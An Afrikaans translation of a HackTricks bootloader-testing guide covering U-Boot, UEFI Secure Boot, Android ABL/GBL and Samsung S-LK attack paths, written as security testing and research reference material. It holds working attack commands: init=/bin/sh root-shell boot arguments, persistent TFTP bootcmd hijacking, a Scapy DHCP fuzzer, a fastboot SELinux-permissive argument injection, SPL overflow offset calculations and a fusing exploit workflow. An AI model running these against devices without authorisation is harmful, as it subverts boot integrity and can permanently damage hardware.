# <span class="translation-source-anchor" id="bootloader-testing"></span>Selflaaier-toetsing

{{#include ../../banners/hacktricks-training.md}}

Die volgende stappe word aanbeveel om toestelopstartkonfigurasies te wysig en selflaaiers soos U-Boot en UEFI-klaslaaiers te toets. Fokus daarop om kode vroeg in die opstartproses uit te voer, handtekening- en terugrolbeskerming te beoordeel, en herstel- of netwerkselflaaipaaie te misbruik.

Verwant: Omseiling van MediaTek-sekuriteitslaai deur bl2_ext te wysig:

{{#ref}}
android-mediatek-secure-boot-bl2_ext-bypass-el3.md
{{#endref}}

## <span class="translation-source-anchor" id="u-boot-quick-wins-and-environment-abuse"></span>Vinnige U-Boot-oorwinnings en misbruik van die omgewing

1. Kry toegang tot die interpreterdop
   - Druk tydens opstart ’n bekende onderbrekingsleutel (dikwels enige sleutel, 0, spasie of ’n bordspesifieke “tower”-sleutelvolgorde) voordat `bootcmd` uitgevoer word, om by die U-Boot-aanporboodskap uit te kom.<sup>[[1]](#references)</sup>

2. Ondersoek opstarttoestand en veranderlikes
   - Nuttige opdragte:
     - `printenv` (stort omgewingsveranderlikes)
     - `bdinfo` (bordinligting, geheue-adresse)
     - `help bootm; help booti; help bootz` (ondersteunde kernopstartmetodes)
     - `help ext4load; help fatload; help tftpboot` (beskikbare laaiers)

3. Wysig opstartargumente om ’n worteldop te kry
   - Voeg `init=/bin/sh` by sodat die kern ’n dop begin in plaas van normale init:
     ```
     # printenv
     # setenv bootargs 'console=ttyS0,115200 root=/dev/mtdblock3 rootfstype=<fstype> init=/bin/sh'
     # saveenv
     # boot    # or: run bootcmd
     ```

4. Netwerkselflaai vanaf jou TFTP-bediener
   - Stel die netwerk op en haal ’n kern-/FIT-beeld van die LAN af:
     ```
     # setenv ipaddr 192.168.2.2      # device IP
     # setenv serverip 192.168.2.1    # TFTP server IP
     # saveenv; reset
     # ping ${serverip}
     # tftpboot ${loadaddr} zImage           # kernel
     # tftpboot ${fdt_addr_r} devicetree.dtb # DTB
     # setenv bootargs "${bootargs} init=/bin/sh"
     # booti ${loadaddr} - ${fdt_addr_r}
     ```

5. Behou veranderinge deur die omgewing te gebruik
   - As omgewingsberging nie skryfbeskerm is nie, kan jy beheer behou:
     ```
     # setenv bootcmd 'tftpboot ${loadaddr} fit.itb; bootm ${loadaddr}'
     # saveenv
     ```
   - Kyk vir veranderlikes soos `bootcount`, `bootlimit`, `altbootcmd`, `boot_targets` wat terugvalpaaie beïnvloed. Verkeerd opgestelde waardes kan herhaaldelike toegang tot die dop moontlik maak.

6. Kyk vir ontfoutings-/onveilige kenmerke
   - Soek na: `bootdelay` > 0, `autoboot` gedeaktiveer, onbeperkte `usb start; fatload usb 0:1 ...`, die vermoë om `loady`/`loads` via serieel te gebruik, `env import` vanaf onbetroubare media, en kerne/ramdisk-beelde wat gelaai word sonder handtekeningkontroles.

7. U-Boot-beeld-/verifikasietoetsing
   - As die platform beweer dat dit veilige/geverifieerde selflaai met FIT-beelde bied, probeer beide ongetekende en gepeuterde beelde:
     ```
     # tftpboot ${loadaddr} fit-unsigned.itb; bootm ${loadaddr}     # should FAIL if FIT sig enforced
     # tftpboot ${loadaddr} fit-signed-badhash.itb; bootm ${loadaddr} # should FAIL
     # tftpboot ${loadaddr} fit-signed.itb; bootm ${loadaddr}        # should only boot if key trusted
     ```
   - Die afwesigheid van `CONFIG_FIT_SIGNATURE`/`CONFIG_(SPL_)FIT_SIGNATURE` of ouer `verify=n`-gedrag laat dikwels toe dat willekeurige loonvragte selflaai.
   - Moenie by ’n eenvoudige toelaat-/weier-resultaat ophou nie: onlangse FIT-navorsing het getoon dat die verifikasiepad self ’n aanvalsvlak vóór verifikasie kan wees. Toets negatiewe gevalle vir ekstern gestoorde FIT-data (`data-offset`, `data-position`, `data-size`), keuse van ondertekende konfigurasies, `loadables` en die hantering van oorlegsels / `extra-conf`.
   - As jy ’n ooreenstemmende bronboom het, is `test/vboot/vboot_test.sh` ’n vinnige manier om FIT-verifikasiegedrag in U-Boot-sandbox te reproduseer voordat jy aan werklike hardeware raak.<sup>[[10]](#references)</sup>

8. Standard Boot (`bootstd`), `extlinux` en script-bootvloeie
   - In moderne U-Boot-bouweergawes is `bootcmd` dikwels bloot ’n omhulsel om Standard Boot. Dit beteken dat skryfbare media, PXE of SPI-flits die werklike vertrouensgrens kan word, selfs wanneer die sigbare omgewing onskadelik lyk.
   - Die `extlinux`-bootmeth soek na `extlinux/extlinux.conf` onder `/` en `/boot`; die script-bootmeth soek eers na `boot.scr.uimg` en daarna na `boot.scr`. Tydens netwerkselflaai kan die scriptlêernaam van `boot_script_dhcp` kom.
   - Nuttige triage-opdragte:
     ```
     # bootflow scan -l
     # bootflow list
     # bootflow select 0; bootflow info -d
     # bootmeth list
     # bootmeth order "extlinux script pxe"
     ```
   - Misbruikscenario’s om te toets: aanvallerbeheerde USB-/SD-media vroeër in `boot_targets`, ’n skryfbare `/boot/extlinux/extlinux.conf`, ’n skelm TFTP-bediener wat `boot.scr` verskaf, of scriptuitvoering via SPI deur middel van `script_offset_f`.
   - As die platform op FIT-verifikasie staatmaak, maak seker dat konfigurasies op konfigurasievlak onderteken word en nie slegs per beeld nie; `required-mode=all` is sterker as om enige enkele vereiste sleutel te aanvaar.

### <span class="translation-source-anchor" id="spl-external-fit-data-copied-before-verification"></span>SPL se eksterne FIT-data word voor verifikasie gekopieer

Vir SPL FIT-laai maak ’n ongeskonde konfigurasiehandtekening nie die metadata van eksterne loonvragte veilig nie. U-Boot sluit `data-position`, `data-offset` en `data-size` uit die ondertekende konfigurasie-eienskappe uit. In geraakte `load_simple_fit()`-paaie lei SPL ’n bronverskuiwing en kopielengte uit daardie velde af, en roep dan `info->read()` **voordat** die beeldhash nagegaan word. ’n Geskepte FIT op skryfbare selflaaimedia kan dus RAM oorskryf sonder om ’n handtekening te vervals. Die ondertekende `load`-eienskap bepaal gewoonlik die bestemming, dus bepaal eers of ’n oormatige kopie vanaf daardie adres die stapel of ander behe data kan bereik.<sup>[[15]](#references)[[16]](#references)</sup>

Volg die bord se werklike laaier en geheuekaart na, eerder as om ’n flitslesing te veronderstel: die gedemonstreerde RAM-laaier het `spl_ram_load_read()` en `memcpy()` bereik. Teken by die oproeppunt `fit_offset` aan, asook enige FIT-basisadres wat die leser byvoeg, die laaier se bloklengte (`spl_get_bl_len(info)`), enige spesifieke vertakkingsbelyning, die gevolglike `read_offset` en oordrag-`size`, die bestemming `src_ptr` en die ligging van die gestoorde terugkeeradres. Kyk of ’n aaneenlopende gekarteerde brongebied die vereiste kopieerafstand dek, of dit die bestemming oorvleuel, en of grepe by die bronposisie ’n wyser na aanvallerbeheerde FIT-data kan verskaf. Die generiese [tegniek om ’n terugkeeradres gedeeltelik te oorskryf](../../binary-exploitation/stack-overflow/ret2win/) is toepaslik as ’n volledige wyser nie aan die laaier se belyningsbeperkings kan voldoen nie.<sup>[[16]](#references)</sup>

In die navorsers se 32-bis AST2600-toetsbouweergawe was `src_ptr` `0x80001000`, en `memcpy` se gestoorde terugkeeradres was by `0x902ffe24`. Hulle het ’n stroomop-bouweergawe gebruik wat met OpenBMC se stapelplasing- en belyningshelpers aangepas is: die RAM-leser het ’n FIT-basis van `0x10000` bygevoeg, en dié helpers het die bronverskuiwing afgerond na onder tot `ARCH_DMA_MINALIGN` (64 grepe). ’n Handige little-endian-wyser by `0x902fffe4` en ’n kopie wat een greep voor die einde gestop het, het slegs die drie lae grepe van die gestoorde terugkeeradres verander en die bekende nul-hoëgreep behou. Die stroomop-RAM-laaier gebruik daarenteen ’n bloklengte van een greep, dus is hierdie 64-greep-belyning en gedeeltelike-oorwryf-ompad nie algemene SPL-vereistes nie. Lei die adresse, laaierbloklengte en kopieomvang vir elke bouweergawe weer af. In die oorspronklike berekening hieronder dui `fit_offset` op die effektiewe FIT-basisbyvoeging deur die RAM-leser, en nie noodwendig op die argument wat aan `load_simple_fit()` deurgegee word nie.<sup>[[16]](#references)</sup>

```text
distance      = saved_return_slot - destination = 0x102fee24
data-position = pointer_slot - distance - fit_offset = 0x7fff11c0
data-size     = distance + 3 = 0x102fee27
```

Die stroomop-regstelling begrens beide die rou `data-size` en die **blokbelynde** oordraggrootte voor `info->read()`. Die oorlegpad gee die werklike buffergrootte deur, terwyl ander aanroepers `CONFIG_SYS_BOOTM_LEN` gebruik, wat slegs ’n ruim boonste grens is en nie bewys dat die bestemming soveel vrye geheue het nie. Wanneer ’n verskaffervurk beoordeel word, verifieer dat hierdie kontroles teenwoordig is en vergelyk die toegelate kopieerreeks met die bord se werklike SPL-stapel en gereserveerde gebiede.<sup>[[15]](#references)[[16]](#references)</sup>

## <span class="translation-source-anchor" id="network-boot-surface-dhcppxe-and-rogue-servers"></span>Netwerklaai-oppervlak (DHCP/PXE) en kwaadwillige bedieners

9. Fuzzing van PXE/DHCP-parameters
   - U-Boot se verouderde BOOTP/DHCP-hantering het geheueveiligheidskwessies gehad. Byvoorbeeld, CVE‑2024‑42040 beskryf geheue-openbaarmaking via vervaardigde DHCP-antwoorde wat grepe uit U-Boot-geheue oor die netwerk kan uitlek.<sup>[[4]](#references)</sup> Toets die DHCP/PXE-kodepaaie met buitengewoon lang/grensgevalwaardes (opsie 67 se selflaailêernaam, verskafferopsies, lêer-/bedienernaamvelde) en let op vir vaslopers/uitlekkings.
   - Minimale Scapy-brokkie om selflaaiparameters tydens netwerkgelaai te stresstoets:
     ```python
     from scapy.all import *
     offer = (Ether(dst='ff:ff:ff:ff:ff:ff')/
              IP(src='192.168.2.1', dst='255.255.255.255')/
              UDP(sport=67, dport=68)/
              BOOTP(op=2, yiaddr='192.168.2.2', siaddr='192.168.2.1', chaddr=b'\xaa\xbb\xcc\xdd\xee\xff')/
              DHCP(options=[('message-type','offer'),
                            ('server_id','192.168.2.1'),
                            # Intentionally oversized and strange values
                            ('bootfile_name','A'*300),
                            ('vendor_class_id','B'*240),
                            'end']))
     sendp(offer, iface='eth0', loop=1, inter=0.2)
     ```
   - Bevestig ook of PXE-lêernaamvelde sonder sanitering aan dop-/laaierlogika deurgegee word wanneer dit aan OS-kant se voorsieningskripte gekoppel word.

10. Toetsing van opdrag-inspuiting deur ’n kwaadwillige DHCP-bediener
   - Stel ’n kwaadwillige DHCP/PXE-diens op en probeer karakters in lêernaam- of opsievelde inspuit om opdraginterpreteerders in latere stadiums van die selflaaiketting te bereik. Metasploit se DHCP-hulpmiddel, `dnsmasq` of pasgemaakte Scapy-skripte werk goed. Isoleer eers die laboratoriumnetwerk.

## <span class="translation-source-anchor" id="soc-rom-recovery-modes-that-override-normal-boot"></span>SoC-ROM-herstelmodusse wat normale selflaai oorheers

Baie SoC’s bied ’n BootROM-“laaier”-modus wat kode oor USB/UART aanvaar, selfs wanneer flitsbeelde ongeldig is. As veilige-selflaai-sekuriteitsfusse nie gebrand is nie, kan dit baie vroeg in die ketting arbitrêre kode-uitvoering moontlik maak.

- NXP i.MX (Seriële aflaaimodus)
  - Gereedskap: `uuu` (mfgtools3) of `imx-usb-loader`.
  - Voorbeeld: `imx-usb-loader u-boot.imx` om ’n pasgemaakte U-Boot uit RAM te laai en uit te voer.
- Allwinner (FEL)
  - Gereedskap: `sunxi-fel`.
  - Voorbeeld: `sunxi-fel -v uboot u-boot-sunxi-with-spl.bin` of `sunxi-fel write 0x4A000000 u-boot-sunxi-with-spl.bin; sunxi-fel exe 0x4A000000`.
- Rockchip (MaskROM)
  - Gereedskap: `rkdeveloptool`.
  - Voorbeeld: `rkdeveloptool db loader.bin; rkdeveloptool ul u-boot.bin` om ’n laaier op te stel en ’n pasgemaakte U-Boot op te laai.

Bepaal of die toestel se veilige-selflaai-eFuses/OTP gebrand is. Indien nie, omseil BootROM-aflaaimodusse dikwels enige hoërvlakverifikasie (U-Boot, kern, wortellêerstelsel) deur jou eerste-fase-vrag direk vanuit SRAM/DRAM uit te voer.

## <span class="translation-source-anchor" id="uefipc-class-bootloaders-quick-checks"></span>UEFI-/PC-klas-selflaailaaiers: vinnige kontroles

11. Knoeiery met ESP, terugrol en toetsing van sleutelregistrasie
   - Monteer die EFI-stelselpartisie (ESP) en kyk vir laaierkomponente: `EFI/Microsoft/Boot/bootmgfw.efi`, `EFI/BOOT/BOOTX64.efi`, `EFI/ubuntu/shimx64.efi`, `grubx64.efi`, verskafferlogo-paaie.
   - Lees die Secure Boot-toestand en sleuteldatabasisse uit die bedryfstelsel uit waar moontlik:
     ```bash
     mokutil --sb-state
     efi-readvar -v PK
     efi-readvar -v KEK
     efi-readvar -v db
     efi-readvar -v dbx
     ```
   - As die platform in Opstellingsmodus is, sleutelregistrasie sonder verifikasie aanvaar, of met ’n toets-/standaardplatformsleutel (PKfail-klas) verskeep word, kan ’n plaaslike administrateur of aanvaller met fisieke toegang hul eie KEK/db registreer en Secure Boot steeds “geaktiveer” laat lyk terwyl willekeurige EFI-binêre lêers gelaai word.<sup>[[3]](#references)</sup>
   - Probeer selflaai met afgegradeerde of bekende kwesbare ondertekende selflaaikomponente as die Secure Boot-herroepings (dbx) nie op datum is nie. As die platform steeds ou shims/selflaaibestuurders vertrou, kan jy dikwels jou eie kern of `grub.cfg` vanaf die ESP laai om volharding te verkry.
   - Op Windows kan gelapte gashere steeds kwesbare ondertekende selflaaibestuurders aanvaar as die ondertekenaar `Microsoft Windows Production PCA 2011` nie in firmware se `dbx` voorkom nie, soos met BlackX waargeneem is.<sup>[[13]](#references)[[14]](#references)</sup> ’n Omseiling in die styl van Baton Drop kan ’n aanvaller se MOK registreer; ’n wettige shim kan dan tydens latere selflaaie ’n EFI-vraglêer laai wat met daardie sleutel onderteken is.<sup>[[12]](#references)[[13]](#references)</sup> As die ou Windows-ondertekenaar later herroep word, word die geregistreerde MOK nie verwyder nie, dus kan die shim-gebaseerde pad voortduur as daardie shim vertrou bly.<sup>[[12]](#references)</sup>
   - Voordat jy hierdie terugrolpad op ’n gemagtigde UEFI-masjien toets, gaan die **effektiewe firmware-herroepstatus** na, nie net die Windows-opdateringsgeskiedenis nie.<sup>[[13]](#references)[[14]](#references)</sup> Microsoft verskaf hierdie leesalleen-kontrole met verhoogde PowerShell-regte vir die 2011-ondertekenaar in `dbx`:<sup>[[14]](#references)</sup>
     ```powershell
     [System.Text.Encoding]::ASCII.GetString((Get-SecureBootUEFI dbx).Bytes) -match 'Microsoft Windows Production PCA 2011'
     ```
     `False` is slegs ’n aanduiding: bevestig die spesifieke ondertekende selflaaikomponent en ander herroepings in ’n laboratoriumomgewing waar herstel moontlik is.<sup>[[12]](#references)[[14]](#references)</sup> ’n Hangende registeropdatering of ’n ondertekeningsertifikaat wat verval het, is nie dieselfde as ’n voltooide `dbx`-herroeping nie.<sup>[[13]](#references)[[14]](#references)</sup>

12. Toetsing van herroepings vir verouderde shim / SBAT / dbx
   - Ou shims wat deur Microsoft onderteken is en verskaffervurke kan steeds as ’n BYOVD-styl-selflaaikitpad dien as herroepings verouderd is. Plaas in ’n geïsoleerde laboratoriumomgewing ’n histories kwesbare shim op die ESP en probeer om jou eie `grubx64.efi` of kern ketting te laai.<sup>[[11]](#references)</sup>
   - Vinnige triage:
     ```bash
     sbverify --list shimx64.efi
     objdump -s -j .sbat shimx64.efi | less
     efibootmgr -v
     ```
   - As die shim steeds loop ondanks die feit dat dit op die herroepingslys is, het die firmware/bedryfstelsel verouderde `dbx`-opdaterings, of vertrou dit ’n gevurkte laaier wat nooit SBAT-beskerming van die oorspronklike projek oorgeneem het nie.

13. Foute in selflaailogo-ontleding (LogoFAIL-klas)
   - Verskeie OEM-/IBV-firmwareweergawes was kwesbaar vir beeldontledingsfoute in DXE wat selflaailogo’s verwerk. As ’n aanvaller ’n spesiaal vervaardigde beeld op die ESP in ’n verskafferspesifieke pad kan plaas (bv. `\EFI\<vendor>\logo\*.bmp`) en die masjien kan herlaai, kan kode-uitvoering tydens vroeë selflaai moontlik wees, selfs met Secure Boot geaktiveer. Toets of die platform logo’s aanvaar wat deur die gebruiker verskaf word, en of daardie paaie vanaf die bedryfstelsel skryfbaar is.<sup>[[2]](#references)</sup>


## <span class="translation-source-anchor" id="androidqualcomm-abl--gbl-android-16-trust-gaps"></span>Vertrouensgapings in Android/Qualcomm ABL + GBL (Android 16)

Op Android 16-toestelle wat Qualcomm se ABL gebruik om die **algemene selflaaierbiblioteek (GBL)** te laai, moet jy bevestig of ABL die UEFI-toepassing wat dit vanaf die `efisp`-partisie laai, **verifieer** . As ABL slegs nagaan of ’n UEFI-toepassing **teenwoordig** is en nie handtekeninge verifieer nie, word ’n skryfprimitief na `efisp` **uitvoering van ongetekende kode vóór die bedryfstelsel laai** tydens selflaai.<sup>[[6]](#references)[[7]](#references)</sup>

Praktiese kontroles en misbruikpaaie:

- **efisp-skryfprimitief**: Jy het ’n manier nodig om ’n pasgemaakte UEFI-toepassing na `efisp` te skryf (wortel-/bevoorregte diens, ’n fout in ’n OEM-toepassing, of ’n herstel-/fastboot-pad). Sonder dit is die GBL-laaigaping nie direk bereikbaar nie.<sup>[[6]](#references)</sup>
- **fastboot OEM-argumentinspuiting** (ABL-fout): Sommige bouweergawes aanvaar ekstra tekens in `fastboot oem set-gpu-preemption` en voeg dit by die kernel-opdragreël. Dit kan gebruik word om permissiewe SELinux af te dwing, wat skryf na beskermde partisies moontlik maak:
  ```bash
  fastboot oem set-gpu-preemption 0 androidboot.selinux=permissive
  ```
  As die toestel reggemaak is, behoort die opdrag ekstra argumente te verwerp.<sup>[[5]](#references)[[6]](#references)</sup>
- **Ontsluiting van die selflaaiprogram via volgehoue vlae**: ’n Selflaaistadium-loongreep kan volgehoue ontsluitingsvlae verander (bv. `is_unlocked=1`, `is_unlocked_critical=1`) om `fastboot oem unlock` na te boots sonder OEM-bediener-/goedkeuringshindernisse. Dit is ’n blywende houdingsverandering ná die volgende herlaai.<sup>[[6]](#references)</sup>

Verdedigings-/triagenotas:

- Bevestig of ABL handtekeningverifikasie uitvoer op die GBL-/UEFI-loongreep vanaf `efisp`. Indien nie, beskou `efisp` as ’n volhardingsoppervlak met hoë risiko.
- Hou dop of ABL se fastboot OEM-hanteerders aangepas is om **argumenttellings te valideer** en bykomende tekens te verwerp.<sup>[[8]](#references)[[9]](#references)</sup>

## <span class="translation-source-anchor" id="samsung-s-lk-compressed-download-callback-overwrite-and-key2-fusing"></span>Samsung S-LK-oorwriting van die saamgeperste-aflaai-terugroeproutine en KEY2-smelting

Die S-LK-PoC implementeer hierdie plaaslike USB-pad vir Exynos `s5e8825` en `s5e9925`; ’n modelnaam alleen is nie genoeg om versoenbaarheid vas te stel nie.<sup>[[17]](#references)</sup> Dit plaas ’n laaier deur die Odin-aflaaiprotokol, voer die saamgeperste-aflaai-uitset voort totdat die USB-antwoord-terugroeproutine bereikbaar is, en vervang daardie terugroeproutine met ’n wyser na voorbereide kode.<sup>[[19]](#references)</sup> Sy oplosser lei die terugroeproutine, bufferuitleg, blok-I/O-roetines en uitvoerbare kartering uit die aangelewerde LK-beeld af en verwerp onverwagte uitlegte, maar kan nie bevestig dat die toestel dieselfde beeld uitvoer nie.<sup>[[18]](#references)</sup> Anders as ’n ongesmelte BootROM-aflaaipad, verkry hierdie benadering eers kode-uitvoering binne die lopende selflaaiprogram en verander dan die vertrouensstatus daarvan.<sup>[[19]](#references)[[21]](#references)</sup>

Gebruik ’n ooreenstemmende voorraadselflaaiprogramargief en toestel-PIT, met die ondertekeningsmateriaal wat `sign_bl.py` verwag.<sup>[[20]](#references)</sup> Die ondertekenaar kontroleer die BL/PIT-produkidentiteit en partisiegroottes voordat dit herondertekende uitsette skryf.<sup>[[20]](#references)</sup> Bou die bewaarplek se Rust Android-herondertekenaar met Cargo voordat jy die ondertekeningswerkvloei gebruik.<sup>[[17]](#references)</sup> Die bouskrip roep die offsetoplosser aan en verpak die selflaaiprogram en PIT vir sy laaier; moenie offsets of ’n bondel van ’n ander bou hergebruik nie.<sup>[[22]](#references)</sup> Met libusb-toegang tot die foon in Odin-modus, is die gedokumenteerde werkvloei:<sup>[[17]](#references)</sup>

```bash
python3 -m pip install -r requirements.txt
./sign_bl.py --soc s5e8825 BL.tar.md5 device.pit
./build_loader.sh --soc s5e8825 BL_RESIGNED.tar.md5 device_RESIGNED.pit
./flash_and_fuse.py --soc s5e8825
```

Die laaier valideer die bondel- en PIT-karterings, roep die OTP-diens aan om Secure Boot KEY2 te skryf en te aktiveer, flits dan die selflaaiprogrambeelde en PIT deur LK-blok-I/O-roetines met hashkontroles ná teruglees.<sup>[[21]](#references)</sup> **Die lontbewerking vind vóór flitsing plaas**: ’n Latere flitsfout kan die vertrouensstatus verander laat, sonder ’n volledige stel ooreenstemmende beelde.<sup>[[21]](#references)</sup> Beskou dit as ’n selflaaikettingbewerking waar herstelbaarheid belangrik is, nie as ’n algemene ontsluiting vir ander Samsung-platforms nie.<sup>[[17]](#references)[[21]](#references)</sup>

## <span class="translation-source-anchor" id="hardware-caution"></span>Hardewarewaarskuwing

Wees versigtig wanneer jy tydens vroeë selflaai met SPI-/NAND-flitsgeheue werk (bv. deur penne te aard om leesbewerkings te omseil), en raadpleeg altyd die flitsgeheuedatablad. Verkeerd getimede kortsluitings kan die toestel of die programmeerder beskadig.

## <span class="translation-source-anchor" id="notes-and-additional-tips"></span>Notas en bykomende wenke

- Probeer `env export -t ${loadaddr}` en `env import -t ${loadaddr}` om omgewingsblobbe tussen RAM en berging te verskuif; sommige platforms laat toe dat omgewingsdata vanaf verwyderbare media sonder verifikasie ingevoer word.
- Vir volharding op Linux-gebaseerde stelsels wat via `extlinux.conf` selflaai, is dit dikwels genoeg om die `APPEND`-reël (om `init=/bin/sh` of `rd.break` in te spuit) op die selflaaipartisie te wysig wanneer geen handtekeningkontroles afgedwing word nie.
- As die teiken dual-slot-/A/B-opdaterings gebruik, hersien die anti-terugrol- en gleuf-desinkroniseringstegnieke in die [oorsig van fermware-ontleding](README.md), sodat jy nie opdateraar-eksklusiewe vertrouensgapings buite die selflaaiprogram self mis nie.
- As gebruikersland `fw_printenv/fw_setenv` verskaf, bevestig dat `/etc/fw_env.config` met die werklike omgewingsberging ooreenstem. Verkeerd ingestelde afsets laat jou toe om die verkeerde MTD-streek te lees/skryf.

## <span class="translation-source-anchor" id="references"></span>Verwysings

- [1] [Metodologie vir fermware-sekuriteitstoetsing](https://scriptingxss.gitbook.io/firmware-security-testing-methodology/)
- [2] [Finding LogoFAIL: Die gevare van beeldontleding tydens stelselselflaai](https://www.binarly.io/blog/finding-logofail-the-dangers-of-image-parsing-during-system-boot)
- [3] [PKfail: Onbetroubare platformsleutels ondermyn veilige selflaai in die UEFI-ekosisteem](https://www.binarly.io/blog/pkfail-untrusted-platform-keys-undermine-secure-boot-on-uefi-ecosystem)
- [4] [CVE-2024-42040-besonderhede](https://nvd.nist.gov/vuln/detail/CVE-2024-42040)
- [5] [Voorafgekeer: Xiaomi ontsluit met twee ongesuiwerde stringe](https://bestwing.me/preempted-unlocking-xiaomi-via-two-unsanitized-strings.html)
- [6] [Qualcomm Snapdragon 8 Elite GBL-uitbuiting laat aanvallers selflaaiprogramme ontsluit](https://www.androidauthority.com/qualcomm-snapdragon-8-elite-gbl-exploit-bootloader-unlock-3648651/)
- [7] [Generiese selflaaiprogram- (GBL-)argitektuur](https://source.android.com/docs/core/architecture/bootloader/generic-bootloader)
- [8] [QcomModulePkg: Stel die deurvoer van onbetroubare invoer na die kern se opdragreël reg](https://git.codelinaro.org/clo/la/abl/tianocore/edk2/-/commit/f09c2fe3d6c42660587460e31be50c18c8c777ab)
- [9] [QcomModulePkg: Voeg ’n kontrole by vir die set-hw-fence-value-opdrag](https://git.codelinaro.org/clo/la/abl/tianocore/edk2/-/commit/78297e8cfe091fc59c42fc33d3490e2008910fe2)
- [10] [Nie geskik om te selflaai nie: U-Boot se FIT-handtekeningverifikasie verbreek](https://www.binarly.io/blog/unfit-to-boot-breaking-u-boots-fit-signature-verification)
- [11] [Kwesbaarheidsnota VU#616257 - Microsoft-ondertekende UEFI-shim-selflaaiprogramme is kwesbaar vir die omseiling van Veilige selflaai](https://kb.cert.org/vuls/id/616257)
- [12] [BlackLotus UEFI-selflaaikit: Mite bevestig](https://www.welivesecurity.com/2023/03/01/blacklotus-uefi-bootkit-myth-confirmed/)
- [13] [BlackX: ’n BlackLotus-agtige UEFI-selflaaikit](https://securelist.com/uefi-bootkit-blackx/121539/)
- [14] [Hoe om Windows Boot Manager-herroepings vir Veilige selflaai-veranderinge te bestuur](https://support.microsoft.com/en-us/servicing/os/windows/2023/03/how-to-manage-the-windows-boot-manager-revocations-for-secure-boot-changes-associated-with-cve-2023)
- [15] [U-Boot-regstelling: Beperk die grootte van eksterne data voordat dit gelees word](https://github.com/u-boot/u-boot/commit/8f71d7170f5c3abadee45683e35ae6d925b6d417)
- [16] [Verborge beneFITs: Omseiling van handtekeningverifikasie in U-Boot SPL](https://www.binarly.io/blog/signature-verification-bypass-in-u-boot-spl)
- [17] [SVE-2026-3546: Laai van ongetekende kode vir S-LK](https://github.com/Gabriel2392/SVE-2026-3546)
- [18] [S-LK-platformafsetherleier](https://github.com/Gabriel2392/SVE-2026-3546/blob/master/resolve.py)
- [19] [S-LK Odin-laaier en lontaandrywer](https://github.com/Gabriel2392/SVE-2026-3546/blob/master/flash_and_fuse.py)
- [20] [S-LK-selflaaiprogram- en PIT-ondertekeningswerkvloei](https://github.com/Gabriel2392/SVE-2026-3546/blob/master/sign_bl.py)
- [21] [S-LK-laaierlading](https://github.com/Gabriel2392/SVE-2026-3546/blob/master/loader/payload.c)
- [22] [S-LK-laaierbou-skrip](https://github.com/Gabriel2392/SVE-2026-3546/blob/master/build_loader.sh)
